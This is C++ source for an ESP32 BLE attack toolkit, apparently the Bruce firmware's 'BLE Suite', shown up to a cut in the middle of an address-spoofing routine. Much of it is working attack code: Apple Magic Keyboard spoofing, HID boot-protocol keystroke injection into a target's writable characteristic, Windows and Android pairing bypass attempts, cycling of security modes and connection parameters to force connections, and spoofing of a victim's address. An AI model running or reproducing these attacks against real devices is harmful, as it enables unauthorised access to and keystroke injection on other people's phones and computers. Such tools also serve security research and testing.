/*
 * BLE Suite v3.1 - Complete BLE attack and analysis toolkit
 * Author: Ninja-jr
 * Version: 3.1
 * Last Updated: 21/07/2026
 *
 * Contains: Vulnerability scanning, HID attacks, FastPair exploits,
 *           HFP attacks, Audio attacks, DuckyScript injection,
 *           BLE Sniffer, Samsung detection, expanded model database,
 *           enhanced manufacturer parsing, and more.
 */

#if !defined(LITE_VERSION)
#include "BLE_Suite.h"
#include "HFP_Exploit.h"
#include "ble_common.h"
#include "ble_death.h"
#include "ble_names.h"
#include "core/display.h"
#include "core/mykeyboard.h"
#include "core/radio_mem.h"
#include "core/utils.h"
#include "core/wifi/wifi_common.h"
#include "fastpair_crypto.h"
#include "modules/NRF24/nrf_jammer_api.h"
#include <SD.h>
#include <algorithm>
#include <functional>
#include <esp_heap_caps.h>
#include <esp_random.h>
#include <globals.h>

int showSubMenu(const char *title, const char *options[], int optionCount);

// Defined near the FastPair section; declared here because the popup spam path
// uses it long before its definition.
static void bleSuiteApplyRandomAddress(const uint8_t *mac);

extern tft_logger tft;
extern BruceConfig bruceConfig;
extern volatile int tftWidth;
extern volatile int tftHeight;

String globalScript = "";
static ScannerData scannerData;

bool BLEStateManager::bleInitialized = false;
std::vector<NimBLEClient *> BLEStateManager::activeClients;
String BLEStateManager::currentDeviceName = "";

// Scan state management
static NimBLEScan *g_pBLEScan = nullptr;
static bool g_bleScanActive = false;

// Device selection cache
SelectedDevice g_selectedDevice;

static bool bleSuiteDelayEsc(uint32_t ms) {
    for (uint32_t elapsed = 0; elapsed < ms; elapsed += 20) {
        if (check(EscPress)) return true;
        uint32_t step = (ms - elapsed < 20) ? (ms - elapsed) : 20;
        vTaskDelay(pdMS_TO_TICKS(step));
    }
    return check(EscPress);
}

//=============================================================================
// Cleanup Function - Only stops scan, doesn't clear data
//=============================================================================

void cleanupBLESuiteState() {
    if (g_pBLEScan) {
        g_pBLEScan->stop();
        g_pBLEScan->clearResults();
        g_bleScanActive = false;
    }
    // DO NOT clear scannerData or g_selectedDevice here
    // They persist between operations
    delay(50);
}

//=============================================================================
// v3.1: Samsung MAC OUI Detection
//=============================================================================

const char *SAMSUNG_MAC_OUIS[] = {"00:1E:DF", "00:23:E7", "00:24:FE", "00:26:5C", "00:27:14", "00:2A:10",
                                  "00:2D:0A", "00:30:FA", "00:35:FE", "00:3C:E4", "00:40:96", "00:44:01",
                                  "00:4A:77", "00:4D:4A", "00:50:F7", "00:54:08", "00:57:7A", "00:5A:38",
                                  "00:5E:88", "00:62:6E", "00:64:22", "00:66:44", "00:68:EB", "00:6A:94",
                                  "00:6C:F0", "00:6E:2A", "00:70:89", "00:72:44", "00:74:04", "00:76:5E",
                                  "00:78:2C", "00:7A:04", "00:7C:2E", "00:7E:58", "00:80:82"};
const int SAMSUNG_MAC_OUIS_COUNT = sizeof(SAMSUNG_MAC_OUIS) / sizeof(SAMSUNG_MAC_OUIS[0]);

bool isSamsungDevice(const NimBLEAddress &address) {
    String mac = String(address.toString().c_str());
    return isSamsungDevice(mac);
}

bool isSamsungDevice(const String &mac) {
    for (int i = 0; i < SAMSUNG_MAC_OUIS_COUNT; i++) {
        if (mac.startsWith(SAMSUNG_MAC_OUIS[i])) return true;
    }
    return false;
}

FastPairVersion detectFastPairVersion(NimBLEAddress target) { return FP_VERSION_2; }

//=============================================================================
// ScannerData Implementation with Snapshot Support
//=============================================================================

ScannerData::ScannerData() {
    mutex = xSemaphoreCreateMutex();
    foundCount = 0;
    dataVersion = 0;
    snapshotCache = nullptr;
    cacheTimestamp = 0;
}

ScannerData::~ScannerData() {
    if (mutex) vSemaphoreDelete(mutex);
    if (snapshotCache) delete snapshotCache;
}

void ScannerData::addDevice(
    const String &name, const String &address, int rssi, bool fastPair, bool hasHFP, uint8_t type,
    uint8_t addressType
) {
    if (xSemaphoreTake(mutex, 10 / portTICK_PERIOD_MS)) {
        bool isDuplicate = false;
        for (size_t i = 0; i < deviceAddresses.size(); i++) {
            if (deviceAddresses[i] == address) {
                isDuplicate = true;
                if (rssi > deviceRssi[i]) deviceRssi[i] = rssi;
                // A later scan/response may know the real name; replace a
                // placeholder MAC rather than keeping the first empty result.
                if (name.length() && name != address &&
                    (deviceNames[i] == deviceAddresses[i] || deviceNames[i].isEmpty())) {
                    deviceNames[i] = name;
                    if (snapshotCache) {
                        delete snapshotCache;
                        snapshotCache = nullptr;
                    }
                }
                break;
            }
        }
        if (!isDuplicate) {
            deviceNames.push_back(name);
            deviceAddresses.push_back(address);
            deviceRssi.push_back(rssi);
            deviceFastPair.push_back(fastPair);
            deviceHasHFP.push_back(hasHFP);
            deviceTypes.push_back(type);
            deviceAddressTypes.push_back(addressType);
            foundCount++;
            dataVersion++;

            if (snapshotCache) {
                delete snapshotCache;
                snapshotCache = nullptr;
            }
        }
        xSemaphoreGive(mutex);
    }
}

bool ScannerData::setDeviceName(int index, const String &name) {
    bool changed = false;
    if (xSemaphoreTake(mutex, 10 / portTICK_PERIOD_MS)) {
        if (index >= 0 && index < (int)deviceNames.size() && name.length()) {
            if (deviceNames[index] != name) {
                deviceNames[index] = name;
                dataVersion++;
                if (snapshotCache) {
                    delete snapshotCache;
                    snapshotCache = nullptr;
                }
                changed = true;
            }
        }
        xSemaphoreGive(mutex);
    }
    return changed;
}

DeviceSnapshot *ScannerData::getSnapshot() {
    if (xSemaphoreTake(mutex, 50 / portTICK_PERIOD_MS)) {
        // The cache is only valid while nothing changed. Comparing dataVersion
        // is what stops a renamed device from showing its MAC again on the next
        // redraw (the old code trusted any cache younger than one second).
        if (snapshotCache && snapshotCache->version == dataVersion) {
            xSemaphoreGive(mutex);
            return snapshotCache;
        }
        if (snapshotCache) {
            delete snapshotCache;
            snapshotCache = nullptr;
        }

        snapshotCache = new DeviceSnapshot();
        snapshotCache->version = dataVersion;
        snapshotCache->count = deviceAddresses.size();
        snapshotCache->timestamp = millis();
        snapshotCache->names = deviceNames;
        snapshotCache->addresses = deviceAddresses;
        snapshotCache->rssi = deviceRssi;
        snapshotCache->fastPair = deviceFastPair;
        snapshotCache->hfp = deviceHasHFP;
        snapshotCache->types = deviceTypes;
        snapshotCache->addressTypes = deviceAddressTypes;

        cacheTimestamp = millis();
        xSemaphoreGive(mutex);
        return snapshotCache;
    }
    return nullptr;
}

bool ScannerData::getDeviceInfo(int index, DeviceInfo &info) {
    bool success = false;
    if (xSemaphoreTake(mutex, 10 / portTICK_PERIOD_MS)) {
        if (index >= 0 && index < (int)deviceAddresses.size()) {
            info.address = deviceAddresses[index];
            info.name = deviceNames[index];
            info.rssi = deviceRssi[index];
            info.hasFastPair = deviceFastPair[index];
            info.hasHFP = deviceHasHFP[index];
            info.deviceType = deviceTypes[index];
            info.addressType = deviceAddressTypes[index];
            success = true;
        }
        xSemaphoreGive(mutex);
    }
    return success;
}

void ScannerData::clear() {
    if (xSemaphoreTake(mutex, 50 / portTICK_PERIOD_MS)) {
        deviceNames.clear();
        deviceAddresses.clear();
        deviceRssi.clear();
        deviceFastPair.clear();
        deviceHasHFP.clear();
        deviceTypes.clear();
        deviceAddressTypes.clear();
        foundCount = 0;
        dataVersion++;

        if (snapshotCache) {
            delete snapshotCache;
            snapshotCache = nullptr;
        }
        xSemaphoreGive(mutex);
    }
}

size_t ScannerData::size() {
    size_t result = 0;
    if (xSemaphoreTake(mutex, 10 / portTICK_PERIOD_MS)) {
        result = deviceAddresses.size();
        xSemaphoreGive(mutex);
    }
    return result;
}

//=============================================================================
// AutoCleanup Implementation
//=============================================================================

AutoCleanup::AutoCleanup(std::function<void()> func, bool enable) : cleanupFunc(func), enabled(enable) {}

AutoCleanup::~AutoCleanup() {
    if (enabled && cleanupFunc) { cleanupFunc(); }
}

void AutoCleanup::disable() { enabled = false; }
void AutoCleanup::enable() { enabled = true; }

//=============================================================================
// isBLEInitialized Implementation
//=============================================================================

bool isBLEInitialized() {
    return BLEStateManager::isBLEActive() || NimBLEDevice::getAdvertising() != nullptr ||
           NimBLEDevice::getScan() != nullptr || NimBLEDevice::getServer() != nullptr;
}

//=============================================================================
// FastPair model database shared with BLE Scan / sniffer (ble_names.cpp)
//=============================================================================

//=============================================================================
// BLE State Manager - FIXED: Always init, handle deinit'd stack
//=============================================================================

bool BLEStateManager::initBLE(const String &name, int powerLevel) {
    if (FORCE_RADIO_TEARDOWN_ON_SWITCH) {
        if (WiFi.getMode() != WIFI_MODE_NULL || wifiConnected) {
            if (wifiConnected) {
                displayWarning("Board with no PSRAM, closing WiFi Stack");
                vTaskDelay(700 / portTICK_PERIOD_MS);
            }
            wifiDisconnect();
            vTaskDelay(300 / portTICK_PERIOD_MS);
        }
    }

    std::string nameStr = name.c_str();
    if (!radioHasMemForBle() || !radioSafeBleInit(nameStr)) {
        displayError(radioLowRamError("Low RAM: free WiFi/SD"), true);
        return false;
    }

    // powerLevel arrives as an esp_power_level_t *index* (ESP_PWR_LVL_P9 == 11),
    // but NimBLEDevice::setPower(int8_t dbm) reads its argument as dBm — so every
    // caller asking for "+9 dBm" was actually requesting +11 dBm and relying on
    // the controller to clamp. BleSpam already uses the enhanced API for this;
    // do the same here so both paths agree.
    if (esp_ble_tx_power_set_enhanced(ESP_BLE_ENHANCED_PWR_TYPE_ADV, 0, (esp_power_level_t)powerLevel) !=
        ESP_OK) {
        esp_ble_tx_power_set(ESP_BLE_PWR_TYPE_ADV, (esp_power_level_t)powerLevel);
    }
    esp_ble_tx_power_set(ESP_BLE_PWR_TYPE_DEFAULT, (esp_power_level_t)powerLevel);

    currentDeviceName = name;
    bleInitialized = true;
    return true;
}

void BLEStateManager::deinitBLE(bool immediate) {
    (void)immediate;
    // Clear the client list even when another module already tore the stack
    // down: those pointers are dangling and would be handed to deleteClient()
    // by the next session.
    if (!bleInitialized && !NimBLEDevice::isInitialized()) {
        activeClients.clear();
        return;
    }
    // Always release clients before the stack disappears. Deleting the NimBLE
    // host while a client pointer survives leaves dangling entries that the
    // next cleanup walks into (use-after-free).
    cleanupAllClients();
    radioSafeBleDeinit();
    bleInitialized = false;
    currentDeviceName = "";
    g_pBLEScan = nullptr;
    g_bleScanActive = false;
}

void BLEStateManager::registerClient(NimBLEClient *client) {
    if (!client) return;
    // Callers often register the client returned by
    // attemptConnectionWithStrategies(), which already registered it. Keep the
    // list unique or one delete leaves a dangling pointer behind.
    for (auto *c : activeClients) {
        if (c == client) return;
    }
    activeClients.push_back(client);
}

void BLEStateManager::unregisterClient(NimBLEClient *client) {
    for (auto it = activeClients.begin(); it != activeClients.end(); ++it) {
        if (*it == client) {
            activeClients.erase(it);
            break;
        }
    }
}

void BLEStateManager::cleanupAllClients() {
    // Only touch clients while the host that owns them is still alive. After a
    // module-level radioSafeBleDeinit() (spam/iBeacon/sniffer/ducky) every entry
    // here is a freed object, and disconnect()/deleteClient() on it is a
    // use-after-free. Dropping the list is the only safe action at that point.
    if (!NimBLEDevice::isInitialized()) {
        activeClients.clear();
        return;
    }
    for (auto client : activeClients) {
        if (client) {
            if (client->isConnected()) client->disconnect();
            NimBLEDevice::deleteClient(client);
        }
    }
    activeClients.clear();
}

bool BLEStateManager::isBLEActive() { return bleInitialized; }
String BLEStateManager::getCurrentDeviceName() { return currentDeviceName; }
size_t BLEStateManager::getActiveClientCount() { return activeClients.size(); }

//=============================================================================
// BLE Attack Manager
//=============================================================================

void BLEAttackManager::prepareForConnection() {
    if (BLEStateManager::isBLEActive()) {
        BLEStateManager::deinitBLE();
        delay(300);
    }

    BLEStateManager::initBLE("Bruce-Attack", ESP_PWR_LVL_P9);
    NimBLEDevice::setMTU(250);
    NimBLEDevice::setSecurityAuth(true, true, true);
    delay(300);
}

void BLEAttackManager::cleanupAfterAttack() {
    BLEStateManager::deinitBLE(true);
    delay(300);
}

bool BLEAttackManager::connectToDevice(
    NimBLEAddress target, NimBLEClient **outClient, bool useExploitHandshake
) {
    NimBLEClient *pClient = NimBLEDevice::createClient();
    if (!pClient) return false;

    BLEStateManager::registerClient(pClient);

    if (useExploitHandshake) {
        pClient->setConnectTimeout(12 * 1000);
        pClient->setConnectionParams(6, 6, 0, 100);
    } else {
        pClient->setConnectTimeout(8 * 1000);
        pClient->setConnectionParams(12, 12, 0, 400);
    }

    bool connected = pClient->connect(target, false);
    if (connected) {
        *outClient = pClient;
        return true;
    }

    BLEStateManager::unregisterClient(pClient);
    NimBLEDevice::deleteClient(pClient);
    return false;
}

DeviceProfile BLEAttackManager::profileDevice(NimBLEAddress target) {
    DeviceProfile profile;
    std::string addressStr = target.toString();
    profile.address = String(addressStr.c_str());
    profile.connected = false;
    profile.hasFastPair = false;
    profile.hasAVRCP = false;
    profile.hasHID = false;
    profile.hasBattery = false;
    profile.hasDeviceInfo = false;

    prepareForConnection();
    NimBLEClient *pClient = nullptr;
    if (!connectToDevice(target, &pClient, false)) {
        cleanupAfterAttack();
        return profile;
    }

    profile.connected = true;
    if (pClient->discoverAttributes()) {
        const std::vector<NimBLERemoteService *> &services = pClient->getServices(true);
        for (auto &service : services) {
            NimBLEUUID uuid = service->getUUID();
            std::string uuidStr = uuid.toString();
            profile.services.push_back(String(uuidStr.c_str()));
            if (uuidStr.find("fe2c") != std::string::npos) profile.hasFastPair = true;
            if (uuidStr.find("110e") != std::string::npos || uuidStr.find("110f") != std::string::npos)
                profile.hasAVRCP = true;
            if (uuidStr.find("1812") != std::string::npos) profile.hasHID = true;
            if (uuidStr.find("180f") != std::string::npos) profile.hasBattery = true;
            if (uuidStr.find("180a") != std::string::npos) profile.hasDeviceInfo = true;

            const std::vector<NimBLERemoteCharacteristic *> &chars = service->getCharacteristics(true);
            for (auto &ch : chars) {
                std::string charUuid = ch->getUUID().toString();
                CharacteristicInfo charInfo;
                charInfo.uuid = String(charUuid.c_str());
                charInfo.canRead = ch->canRead();
                charInfo.canWrite = ch->canWrite();
                charInfo.canNotify = ch->canNotify();
                profile.characteristics.push_back(charInfo);
            }
        }
    }

    pClient->disconnect();
    BLEStateManager::unregisterClient(pClient);
    NimBLEDevice::deleteClient(pClient);
    cleanupAfterAttack();
    return profile;
}

//=============================================================================
// Connection Strategy Engine
//=============================================================================

NimBLEClient *attemptConnectionWithStrategies(NimBLEAddress target, String &connectionMethod) {
    NimBLEClient *pClient = nullptr;
    showAttackProgress("Trying normal connection...", TFT_WHITE);

    BLEAttackManager bleManager;
    bleManager.prepareForConnection();
    if (bleManager.connectToDevice(target, &pClient, false)) {
        connectionMethod = "Normal connection";
        return pClient;
    }
    bleManager.cleanupAfterAttack();

    delay(500);
    showAttackProgress("Trying aggressive connection...", TFT_YELLOW);
    bleManager.prepareForConnection();
    NimBLEDevice::setPower(ESP_PWR_LVL_P9);
    pClient = NimBLEDevice::createClient();
    if (pClient) {
        BLEStateManager::registerClient(pClient);
        pClient->setConnectTimeout(12 * 1000);
        pClient->setConnectionParams(6, 6, 0, 100);
        if (pClient->connect(target, false)) {
            connectionMethod = "Aggressive connection";
            return pClient;
        }
        BLEStateManager::unregisterClient(pClient);
        NimBLEDevice::deleteClient(pClient);
    }
    bleManager.cleanupAfterAttack();

    if (bleSuiteDelayEsc(500)) return nullptr;
    showAttackProgress("Trying exploit-based connection...", TFT_ORANGE);
    BLEStateManager::deinitBLE(true);
    if (bleSuiteDelayEsc(800)) return nullptr;
    if (!BLEStateManager::initBLE("Bruce-Exploit", ESP_PWR_LVL_P9)) { return nullptr; }
    NimBLEDevice::setSecurityAuth(false, false, false);
    if (bleSuiteDelayEsc(500)) {
        BLEStateManager::deinitBLE(true);
        return nullptr;
    }

    pClient = NimBLEDevice::createClient();
    if (pClient) {
        BLEStateManager::registerClient(pClient);
        pClient->setConnectTimeout(15 * 1000);
        pClient->setConnectionParams(12, 12, 0, 400);
        for (int attempt = 0; attempt < 3; attempt++) {
            if (pClient->connect(target, false)) {
                connectionMethod = "Exploit-based connection";
                return pClient;
            }
            delay(300);
        }
        BLEStateManager::unregisterClient(pClient);
        NimBLEDevice::deleteClient(pClient);
    }

    bool hasHFP = false;
    DeviceInfo info;
    for (size_t i = 0; i < scannerData.size(); i++) {
        if (scannerData.getDeviceInfo(i, info)) {
            if (info.address == target.toString().c_str()) {
                hasHFP = info.hasHFP;
                break;
            }
        }
    }

    if (hasHFP) {
        showAttackProgress("Trying HFP exploit connection...", TFT_CYAN);
        HFPExploitEngine hfp;
        if (hfp.establishHFPConnection(target)) {
            NimBLEClient *pClient = NimBLEDevice::createClient();
            if (pClient) {
                BLEStateManager::registerClient(pClient);
                pClient->setConnectTimeout(8 * 1000);
                if (pClient->connect(target, false)) {
                    connectionMethod = "HFP Exploit connection";
                    return pClient;
                }
                BLEStateManager::unregisterClient(pClient);
                NimBLEDevice::deleteClient(pClient);
            }
        }
    }

    return nullptr;
}

//=============================================================================
// HID Exploit Engine
//=============================================================================

HIDDeviceProfile HIDExploitEngine::analyzeHIDDevice(NimBLEAddress target, const String &name, int rssi) {
    HIDDeviceProfile profile;
    profile.deviceName = name;
    profile.rssi = rssi;
    profile.osType = "Unknown";
    profile.supportsBootProtocol = false;
    profile.supportsReportProtocol = false;
    profile.requiresAuthentication = true;
    profile.hasExistingBond = false;
    profile.vendorId = 0;
    profile.productId = 0;
    profile.connectionBehavior = 0;
    profile.isAppleDevice = false;
    profile.isWindowsDevice = false;
    profile.isAndroidDevice = false;
    profile.isLinuxDevice = false;
    profile.isIoTDevice = false;
    profile.suggestedAttack = "Standard";

    String nameLower = name;
    nameLower.toLowerCase();

    if (nameLower.indexOf("apple") != -1 || nameLower.indexOf("magic") != -1 ||
        nameLower.indexOf("ipad") != -1 || nameLower.indexOf("iphone") != -1 ||
        nameLower.indexOf("mac") != -1 || name.indexOf("Apple") != -1) {
        profile.osType = "macOS/iOS";
        profile.isAppleDevice = true;
        profile.suggestedAttack = "AppleSpoof";
        profile.requiresAuthentication = false;
    } else if (
        nameLower.indexOf("surface") != -1 || nameLower.indexOf("windows") != -1 ||
        nameLower.indexOf("microsoft") != -1 || nameLower.indexOf("xbox") != -1
    ) {
        profile.osType = "Windows";
        profile.isWindowsDevice = true;
        profile.suggestedAttack = "WindowsBypass";
        profile.requiresAuthentication = true;
    } else if (
        nameLower.indexOf("android") != -1 || nameLower.indexOf("google") != -1 ||
        nameLower.indexOf("pixel") != -1 || nameLower.indexOf("samsung") != -1
    ) {
        profile.osType = "Android";
        profile.isAndroidDevice = true;
        profile.suggestedAttack = "AndroidJustWorks";
        profile.requiresAuthentication = false;
    } else if (
        nameLower.indexOf("linux") != -1 || nameLower.indexOf("raspberry") != -1 ||
        nameLower.indexOf("pi") != -1
    ) {
        profile.osType = "Linux";
        profile.isLinuxDevice = true;
        profile.suggestedAttack = "BootProtocol";
        profile.requiresAuthentication = false;
    } else if (
        nameLower.indexOf("tv") != -1 || nameLower.indexOf("smart") != -1 || nameLower.indexOf("iot") != -1
    ) {
        profile.osType = "IoT";
        profile.isIoTDevice = true;
        profile.suggestedAttack = "StateConfusion";
        profile.requiresAuthentication = true;
    }

    if (rssi > -50) {
        profile.connectionBehavior = 2;
    } else if (rssi > -70) {
        profile.connectionBehavior = 1;
    } else {
        profile.connectionBehavior = 0;
    }

    return profile;
}

bool HIDExploitEngine::tryAppleMagicSpoof(NimBLEAddress target, HIDDeviceProfile profile) {
    AutoCleanup cleanup([]() { BLEStateManager::deinitBLE(true); });

    showAttackProgress("Spoofing Apple Magic Keyboard...", TFT_CYAN);

    BLEStateManager::deinitBLE();
    delay(300);
    BLEStateManager::initBLE("Magic Keyboard");
    NimBLEDevice::setPower(ESP_PWR_LVL_P9);
    NimBLEDevice::setSecurityAuth(false, false, false);

    NimBLEAdvertising *pAdvertising = NimBLEDevice::getAdvertising();
    if (pAdvertising) {
        uint8_t appleData[] = {0x4C, 0x00, 0x02, 0x00};
        pAdvertising->setManufacturerData(appleData, sizeof(appleData));
        pAdvertising->addServiceUUID(NimBLEUUID("1812"));
        pAdvertising->setAppearance(0x03C1);
        pAdvertising->start(0);
        delay(100);
        pAdvertising->stop();
    }

    NimBLEClient *pClient = NimBLEDevice::createClient();
    if (!pClient) return false;

    BLEStateManager::registerClient(pClient);

    pClient->setConnectTimeout(6 * 1000);
    pClient->setConnectionParams(12, 12, 0, 400);
    bool connected = pClient->connect(target, false);

    if (connected) {
        showAttackProgress("Apple spoof successful!", TFT_GREEN);
        pClient->disconnect();
        BLEStateManager::unregisterClient(pClient);
        NimBLEDevice::deleteClient(pClient);
        cleanup.disable();
        return true;
    }

    BLEStateManager::unregisterClient(pClient);
    NimBLEDevice::deleteClient(pClient);
    return false;
}

bool HIDExploitEngine::tryWindowsHIDBypass(NimBLEAddress target, HIDDeviceProfile profile) {
    AutoCleanup cleanup([]() { BLEStateManager::deinitBLE(true); });

    showAttackProgress("Attempting Windows HID bypass...", TFT_CYAN);

    BLEStateManager::deinitBLE();
    delay(300);
    BLEStateManager::initBLE("HID Keyboard");
    NimBLEDevice::setPower(ESP_PWR_LVL_P9);
    NimBLEDevice::setSecurityAuth(true, false, false);

    for (int attempt = 0; attempt < 3; attempt++) {
        NimBLEClient *pClient = NimBLEDevice::createClient();
        if (pClient) {
            BLEStateManager::registerClient(pClient);

            pClient->setConnectTimeout(4 * 1000);

            if (attempt == 0) pClient->setConnectionParams(6, 6, 0, 100);
            else if (attempt == 1) pClient->setConnectionParams(200, 200, 0, 600);
            else pClient->setConnectionParams(7, 3200, 0, 800);

            bool connected = pClient->connect(target, false);

            if (connected) {
                showAttackProgress("Windows bypass successful!", TFT_GREEN);
                pClient->disconnect();
                BLEStateManager::unregisterClient(pClient);
                NimBLEDevice::deleteClient(pClient);
                cleanup.disable();
                return true;
            }
            BLEStateManager::unregisterClient(pClient);
            NimBLEDevice::deleteClient(pClient);
        }
        delay(200);
    }
    return false;
}

bool HIDExploitEngine::tryAndroidJustWorks(NimBLEAddress target, HIDDeviceProfile profile) {
    AutoCleanup cleanup([]() { BLEStateManager::deinitBLE(true); });

    showAttackProgress("Testing Android Just-Works pairing...", TFT_CYAN);

    BLEStateManager::deinitBLE();
    delay(300);
    BLEStateManager::initBLE("Android Keyboard");
    NimBLEDevice::setSecurityAuth(false, false, false);
    NimBLEDevice::setPower(ESP_PWR_LVL_P9);

    NimBLEClient *pClient = NimBLEDevice::createClient();
    if (!pClient) return false;

    BLEStateManager::registerClient(pClient);

    pClient->setConnectTimeout(8 * 1000);
    pClient->setConnectionParams(12, 12, 0, 400);
    bool connected = pClient->connect(target, true);

    if (connected) {
        showAttackProgress("Android Just-Works worked!", TFT_GREEN);
        pClient->disconnect();
        BLEStateManager::unregisterClient(pClient);
        NimBLEDevice::deleteClient(pClient);
        cleanup.disable();
        return true;
    }

    BLEStateManager::unregisterClient(pClient);
    NimBLEDevice::deleteClient(pClient);
    return false;
}

bool HIDExploitEngine::tryBootProtocolInjection(NimBLEAddress target, HIDDeviceProfile profile) {
    AutoCleanup cleanup([]() { BLEStateManager::deinitBLE(true); });

    showAttackProgress("Attempting Boot Protocol injection...", TFT_CYAN);

    BLEStateManager::deinitBLE();
    delay(300);
    BLEStateManager::initBLE("Boot Keyboard");
    NimBLEDevice::setPower(ESP_PWR_LVL_P9);

    NimBLEClient *pClient = NimBLEDevice::createClient();
    if (!pClient) return false;

    BLEStateManager::registerClient(pClient);

    pClient->setConnectTimeout(5 * 1000);
    pClient->setConnectionParams(6, 6, 0, 100);
    bool connected = pClient->connect(target, false);

    if (connected) {
        // A boot-mode HID report only counts as injected when a HID service
        // exists AND a writable characteristic actually accepted the bytes.
        bool injected = false;
        NimBLERemoteService *pHIDService = pClient->getService(NimBLEUUID((uint16_t)0x1812));
        if (pHIDService) {
            uint8_t bootReport[] = {0x00, 0x00, 0x04, 0x00, 0x00, 0x00, 0x00, 0x00};
            const std::vector<NimBLERemoteCharacteristic *> &chars = pHIDService->getCharacteristics(true);
            for (auto &ch : chars) {
                if (ch->canWrite() && ch->writeValue(bootReport, sizeof(bootReport), true)) {
                    injected = true;
                    break;
                }
            }
        }

        pClient->disconnect();
        BLEStateManager::unregisterClient(pClient);
        NimBLEDevice::deleteClient(pClient);
        cleanup.disable();

        if (injected) showAttackProgress("Boot Protocol injection successful!", TFT_GREEN);
        else showAttackProgress("Connected, no writable HID report", TFT_ORANGE);
        return injected;
    }
    showAttackProgress("Boot Protocol: connect failed", TFT_RED);
    BLEStateManager::unregisterClient(pClient);
    NimBLEDevice::deleteClient(pClient);
    return false;
}

bool HIDExploitEngine::tryRapidStateConfusion(NimBLEAddress target, HIDDeviceProfile profile) {
    AutoCleanup cleanup([]() { BLEStateManager::deinitBLE(true); });

    showAttackProgress("Rapid state confusion attack...", TFT_CYAN);

    for (int i = 0; i < 5; i++) {
        if (check(EscPress)) return false;
        BLEStateManager::deinitBLE(true);
        if (bleSuiteDelayEsc(50)) return false;
        if (!BLEStateManager::initBLE("Confusion" + String(i), ESP_PWR_LVL_P9)) return false;

        NimBLEClient *pClient = NimBLEDevice::createClient();
        if (pClient) {
            BLEStateManager::registerClient(pClient);

            pClient->setConnectTimeout(1 * 1000);
            pClient->setConnectionParams(6, 6, 0, 100);
            bool connected = pClient->connect(target, false);

            if (connected) {
                showAttackProgress("State confusion worked!", TFT_GREEN);
                pClient->disconnect();
                BLEStateManager::unregisterClient(pClient);
                NimBLEDevice::deleteClient(pClient);
                cleanup.disable();
                return true;
            }
            BLEStateManager::unregisterClient(pClient);
            NimBLEDevice::deleteClient(pClient);
        }
        delay(100);
    }
    return false;
}

bool HIDExploitEngine::tryHIDReportPreconnection(NimBLEAddress target, HIDDeviceProfile profile) {
    AutoCleanup cleanup([]() { BLEStateManager::deinitBLE(true); });

    showAttackProgress("HID report pre-connection attack...", TFT_CYAN);

    BLEStateManager::deinitBLE();
    delay(300);
    BLEStateManager::initBLE("Preconnect HID");
    NimBLEDevice::setPower(ESP_PWR_LVL_P9);

    NimBLEAdvertising *pAdvertising = NimBLEDevice::getAdvertising();
    if (pAdvertising) {
        uint8_t hidReport[] = {0x00, 0x00, 0x04, 0x00, 0x00, 0x00, 0x00, 0x00};
        uint8_t hidReportWithId[10] = {0xFF, 0xFF};
        memcpy(&hidReportWithId[2], hidReport, sizeof(hidReport));
        pAdvertising->setManufacturerData(hidReportWithId, sizeof(hidReportWithId));
        pAdvertising->start(0);
        delay(50);
        pAdvertising->stop();
    }

    NimBLEClient *pClient = NimBLEDevice::createClient();
    if (!pClient) return false;

    BLEStateManager::registerClient(pClient);

    pClient->setConnectTimeout(6 * 1000);
    bool connected = pClient->connect(target, false);

    if (connected) {
        showAttackProgress("Pre-connection attack worked!", TFT_GREEN);
        pClient->disconnect();
        BLEStateManager::unregisterClient(pClient);
        NimBLEDevice::deleteClient(pClient);
        cleanup.disable();
        return true;
    }

    BLEStateManager::unregisterClient(pClient);
    NimBLEDevice::deleteClient(pClient);
    return false;
}

bool HIDExploitEngine::tryConnectionParameterAttack(NimBLEAddress target, HIDDeviceProfile profile) {
    AutoCleanup cleanup([]() { BLEStateManager::deinitBLE(true); });

    showAttackProgress("Connection parameter attack...", TFT_CYAN);

    const int paramSets[][4] = {
        {6,   6,    0, 100 },
        {200, 200,  0, 600 },
        {7,   3200, 0, 800 },
        {48,  48,   0, 500 },
        {24,  40,   2, 400 },
        {80,  80,   4, 1000}
    };

    for (int i = 0; i < 6; i++) {
        if (check(EscPress)) return false;
        BLEStateManager::deinitBLE(true);
        if (bleSuiteDelayEsc(100)) return false;
        if (!BLEStateManager::initBLE("ParamAttack" + String(i), ESP_PWR_LVL_P9)) return false;

        NimBLEClient *pClient = NimBLEDevice::createClient();
        if (pClient) {
            BLEStateManager::registerClient(pClient);

            pClient->setConnectTimeout(4 * 1000);
            pClient->setConnectionParams(paramSets[i][0], paramSets[i][1], paramSets[i][2], paramSets[i][3]);

            bool connected = pClient->connect(target, false);
            if (connected) {
                showAttackProgress("Connection accepted with params", TFT_GREEN);
                pClient->disconnect();
                BLEStateManager::unregisterClient(pClient);
                NimBLEDevice::deleteClient(pClient);
                cleanup.disable();
                return true;
            }
            BLEStateManager::unregisterClient(pClient);
            NimBLEDevice::deleteClient(pClient);
        }
    }
    return false;
}

bool HIDExploitEngine::trySecurityModeBypass(NimBLEAddress target, HIDDeviceProfile profile) {
    AutoCleanup cleanup([]() { BLEStateManager::deinitBLE(true); });

    showAttackProgress("Security mode bypass attempts...", TFT_CYAN);

    const int securityModes[][3] = {
        {0, 0, 0},
        {1, 0, 0},
        {0, 1, 0},
        {1, 1, 0},
        {0, 0, 1},
        {1, 0, 1}
    };

    for (int i = 0; i < 6; i++) {
        if (check(EscPress)) return false;
        BLEStateManager::deinitBLE(true);
        if (bleSuiteDelayEsc(100)) return false;
        if (!BLEStateManager::initBLE("SecBypass" + String(i), ESP_PWR_LVL_P9)) return false;
        NimBLEDevice::setSecurityAuth(securityModes[i][0], securityModes[i][1], securityModes[i][2]);

        NimBLEClient *pClient = NimBLEDevice::createClient();
        if (pClient) {
            BLEStateManager::registerClient(pClient);
            pClient->setConnectTimeout(6 * 1000);
            bool connected = pClient->connect(target, true);
            if (connected) {
                showAttackProgress("Security bypass successful!", TFT_GREEN);
                pClient->disconnect();
                BLEStateManager::unregisterClient(pClient);
                NimBLEDevice::deleteClient(pClient);
                cleanup.disable();
                return true;
            }
            BLEStateManager::unregisterClient(pClient);
            NimBLEDevice::deleteClient(pClient);
        }
    }
    return false;
}

bool HIDExploitEngine::tryAddressSpoofingAttack(NimBLEAddress target, HIDDeviceProfile profile) {
    AutoCleanup cleanup([]() { BLEStateManager::deinitBLE(true); });

    showAttackProgress("Address spoofing attack...", TFT_CYAN);

    std::string originalAddr = target.toString();
    if (originalAddr.length() >= 17) {
        std::string spoofedAddr = originalAddr.substr(0, 9) + "AA:BB:CC";

        BLEStateManager::deinitBLE(true);
